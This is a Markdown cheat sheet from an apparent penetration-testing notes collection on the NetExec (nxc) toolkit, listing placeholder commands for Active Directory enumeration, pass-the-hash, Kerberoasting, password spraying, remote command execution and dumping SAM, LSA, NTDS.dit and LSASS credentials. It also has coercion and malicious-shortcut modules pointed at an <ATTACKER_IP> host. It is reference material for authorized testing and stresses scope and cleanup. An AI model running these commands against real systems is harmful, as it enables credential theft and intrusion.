# NetExec

Back to [Services](README.md) | Related: [SMB](smb.md) | [LDAP](ldap.md) | [AD Enumeration](../ad/enumeration.md) | [BloodyAD](../ad/bloodyad.md)

[NetExec](https://github.com/Pennyw0rth/NetExec) is a network service exploitation and enumeration toolkit. The `nxc` command replaces the older `crackmapexec` command and works across SMB, LDAP, MSSQL, SSH, WinRM, FTP, RDP, and other protocols.

Use these commands only against systems you are authorized to test. Confirm the target, credential, and action before changing remote state.

## Installation

Standard installation:

```bash
sudo apt install pipx git
pipx ensurepath
pipx install git+https://github.com/Pennyw0rth/NetExec
nxc --version
```

Verify the installation:

```bash
nxc --help
nxc smb --help
```

## Core Syntax

Basic structure:

```bash
nxc <PROTOCOL> <TARGET> -u '<USERNAME>' -p '<PASSWORD>' [OPTIONS]
```

Target formats:

```bash
nxc smb <TARGET_IP>              # Single host
nxc smb <TARGET_CIDR>            # CIDR range
nxc smb <TARGET_RANGE>           # Address range, for example 10.0.0.10-20
nxc smb <TARGETS_FILE>           # File containing targets
```

## Modules

Reference: [Cool Tools: NetExec (NXC) - Modules Deep Dive](https://raxis.com/blog/cool-tools-netexec-nxc-modules-deep-dive/)

Modules are protocol-specific extensions. SMB modules and LDAP modules are not interchangeable, so list modules for the protocol you are targeting.

```bash
nxc smb -L
nxc ldap -L
```

Check the options for a module before running it:

```bash
nxc smb -M <MODULE> --options
nxc ldap -M <MODULE> --options
```

Run a module with the normal authentication options:

```bash
nxc <PROTOCOL> <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M <MODULE>
```

Some modules accept additional options with `-o`:

```bash
nxc <PROTOCOL> <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M <MODULE> \
  -o OPTION=<VALUE>
```

High-value modules:

| Module | Protocol | Use |
|---|---|---|
| `gpp_password` | SMB | Encrypted passwords in SYSVOL GPP XML files |
| `gpp_autologin` | SMB | AutoLogon credentials stored through GPP |
| `laps` | LDAP | Read LAPS passwords with sufficient AD rights |
| `zerologon` | SMB | Check for CVE-2020-1472 without exploiting it |
| `coerce_plus` | SMB | Test multiple authentication coercion techniques |

Module tips:

* Run credential-free checks such as `zerologon` before authenticated enumeration.
* Read `--options` for every module; some flags materially change the collection.
* Pipe noisy modules through `| tee <OUTPUT_FILE>` so results are preserved.
* Recheck `-L` after updating NetExec because modules are added, renamed, and consolidated often.

## Authentication

Null session:

```bash
nxc smb <TARGET_IP> -u '' -p ''
nxc ldap <TARGET_IP> -u '' -p ''
```

Guest account:

```bash
nxc smb <TARGET_IP> -u 'guest' -p ''
```

Password authentication:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --local-auth
```

Pass-the-Hash:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<LM_HASH>:<NT_HASH>'
```

Kerberos:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -k
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -k
nxc ldap <TARGET_IP> --use-kcache
```

Credential files:

```bash
nxc smb <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE>
nxc smb <TARGET_IP> -u <USERS_FILE> -H <HASHES_FILE>
```

## SMB Operations

### Information Gathering

```bash
# Basic enumeration
nxc smb <TARGET_IP>
nxc smb <TARGET_IP> -u '' -p '' --shares
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares

# Users
nxc smb <TARGET_IP> -u '' -p '' --users
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --users
nxc smb <TARGET_IP> -u '' -p '' --rid-brute

# Groups
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --groups
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --local-groups

# Sessions
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sessions
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --loggedon-users

# Password policy
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --pass-pol
```

Comprehensive enumeration:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --shares --users --groups --local-groups \
  --loggedon-users --sessions --rid-brute --pass-pol
```

SMB signing detection:

```bash
nxc smb <TARGET_IP> --gen-relay-list <RELAY_TARGETS_FILE>
nxc smb <TARGET_CIDR> --gen-relay-list <RELAY_TARGETS_FILE>
```

### File Operations

List shares:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares
```

Download a file:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --get-file '<REMOTE_PATH>' '<LOCAL_PATH>' --share '<SHARE>'
```

Upload a file:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --put-file '<LOCAL_PATH>' '<REMOTE_PATH>' --share '<SHARE>'
```

Spider shares:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus -o READ_ONLY=false
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus -o EXCLUDE_DIR=IPC$,ADMIN$
```

### Command Execution

Execute a command:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'ipconfig /all'
```

Execute PowerShell:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -X 'Get-Process'
```

## LDAP Operations

### User and Group Enumeration

```bash
# Unauthenticated
nxc ldap <TARGET_IP> -u '' -p '' --users
nxc ldap <TARGET_IP> -u '' -p '' --groups

# Authenticated
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --users
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --groups

# Advanced
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --users --groups --admin-count \
  --trusted-for-delegation --password-not-required
```

### Kerberos Attacks

Kerberoasting:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --kerberoasting <KERBEROAST_OUTPUT>
```

AS-REP roasting:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --asreproast <ASREP_OUTPUT>

nxc ldap <TARGET_IP> -u <USERS_FILE> -p '' \
  --asreproast <ASREP_OUTPUT>
```

### BloodHound Collection

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound \
  --dns-server <DNS_IP> --dns-tcp -c All

nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound \
  --dns-server <DNS_IP> -c DCOnly
```

### LDAP Security Checks

LDAP signing and binding:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M ldap-checker
```

Channel binding:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M ldap-checker \
  -o ACTION=CHANNELBIND
```

### Delegation Enumeration

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --trusted-for-delegation
```

### Active Directory Certificate Services

Enumerate ADCS:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs
```

Check certificate templates:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs \
  -o SERVER=<CA_SERVER>
```

### Machine Account Operations

MachineAccountQuota:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M maq
```

Pre-Windows 2000 computer accounts:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M pre2k
```

## MSSQL Operations

Authentication and information:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -d '<DATABASE>'
```

Command execution with `xp_cmdshell`:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  -x 'powershell -c Get-Host'
```

File operations:

```bash
# Download
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --get-file '<LOCAL_OUTPUT>' '<REMOTE_FILE>'

# Upload
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --put-file '<LOCAL_FILE>' '<REMOTE_PATH>'
```

Database queries:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  -q 'SELECT @@VERSION'

nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --query 'SELECT name FROM sys.databases'
```

## FTP Operations

Directory listing:

```bash
nxc ftp <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ls
nxc ftp <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ls '<REMOTE_DIR>'
```

File retrieval:

```bash
nxc ftp <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --ls '<REMOTE_DIR>' --get '<FILENAME>'
```

## SSH Operations

Authentication:

```bash
nxc ssh <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc ssh <TARGET_IP> -u '<USERNAME>' --key-file <KEY_FILE>
```

Command execution:

```bash
nxc ssh <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'uname -a'
```

## WinRM Operations

Authentication and execution:

```bash
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -X 'Get-Process'
```

## Credential Harvesting

### Local Credential Extraction

SAM database:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam
```

LSA secrets:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --lsa
```

DPAPI credentials:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --dpapi
```

Combined extraction:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam --lsa --dpapi
```

### Domain Credential Extraction

NTDS.dit extraction:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds --user '<USERNAME>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M ntdsutil
```

LSASS process memory:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M nanodump
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M handlekatz
```

### LAPS

Read LAPS passwords with an account that has the required AD permissions:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M laps
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
```

### Group Managed Service Accounts

Enumerate gMSA:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --gmsa
```

Convert a gMSA ID:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --gmsa-convert-id '<GMSA_ID>'
```

Decrypt a gMSA password:

```bash
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --gmsa-decrypt-lsa '<GMSA_ACCOUNT>'
```

### GPP Passwords and AutoLogin

Microsoft patched the GPP credential issue in 2014, but upgraded environments may still contain legacy XML in SYSVOL.

```bash
# Encrypted passwords in GPP XML files
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password

# AutoLogon credentials stored through GPP
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_autologin
```

Both modules only need standard domain user credentials and are worth running on every internal assessment.

### Cloud Credentials

Microsoft Online Services account:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M msol
```

## Password Spraying

Single password against multiple users:

```bash
nxc smb <TARGET_IP> -u <USERS_FILE> -p '<PASSWORD>' \
  --continue-on-success
```

Multiple passwords without a cartesian product:

```bash
nxc smb <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE> \
  --no-bruteforce --continue-on-success
```

Add a delay to reduce lockout risk:

```bash
nxc smb <TARGET_IP> -u <USERS_FILE> -p '<PASSWORD>' \
  --continue-on-success --delay 5
```

Multi-protocol spraying:

```bash
nxc smb <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE> \
  --continue-on-success

nxc winrm <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE> \
  --continue-on-success

nxc ssh <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE> \
  --continue-on-success

nxc ldap <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE> \
  --continue-on-success
```

## Vulnerability Scanning

### Common Active Directory Vulnerabilities

ZeroLogon, CVE-2020-1472:

```bash
nxc smb <DC_IP> -u '' -p '' -M zerologon
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M zerologon
```

The module checks the vulnerable condition without completing the attack. Run the unauthenticated check early.

PetitPotam:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M petitpotam
```

noPac, CVE-2021-42278 and CVE-2021-42287:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M nopac
```

PrintNightmare, CVE-2021-1675:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M printnightmare
```

SamAccountName spoofing:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M nopac
```

### Coercion Checks

Test multiple coercion techniques:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M coerce_plus

nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M coerce_plus \
  -o LISTENER=<ATTACKER_IP>
```

A host that coerces authentication is a relay candidate. Pair it with the appropriate listener and relay tooling only within the authorized scope.

Individual checks:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M petitpotam
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M dfscoerce
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M printerbug
```

## Advanced Modules

### WebDAV Detection

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
nxc smb <TARGET_CIDR> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
```

### Endpoint Protection Enumeration

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av \
  -o SHOWALL=true
```

### Veeam Credential Extraction

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M veeam
```

### UNC Path Injection

Create shortcuts:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M slinky \
  -o SERVER=<ATTACKER_IP> NAME=document.lnk
```

Clean up shortcuts:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M slinky \
  -o CLEANUP=True
```

### SMB Share Analysis

Enumerate interesting files:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o DOWNLOAD_FLAG=True
```

Search for specific extensions:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o EXTENSIONS=xlsx,docx,pdf
```

## Registry Operations

Read a registry key:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M reg \
  -o KEY=<REGISTRY_PATH>
```

Write a registry value:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M reg \
  -o KEY=<REGISTRY_PATH> VALUE=<DATA> TYPE=<TYPE>
```

## WMI Operations

Execute a WMI command:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M wmi_exec \
  -o COMMAND='whoami'
```

## Operational Notes

* Record the source, target, and permission used for every action.
* Check the password policy before spraying to reduce lockout risk.
* Prefer read-only enumeration before write or execution modules.
* Confirm module requirements and side effects with `nxc <PROTOCOL> -M <MODULE> --help`.
* Clean up uploaded files, shortcuts, and other changes when authorized.
* Do not publish credentials, hashes, or real target data in these notes.
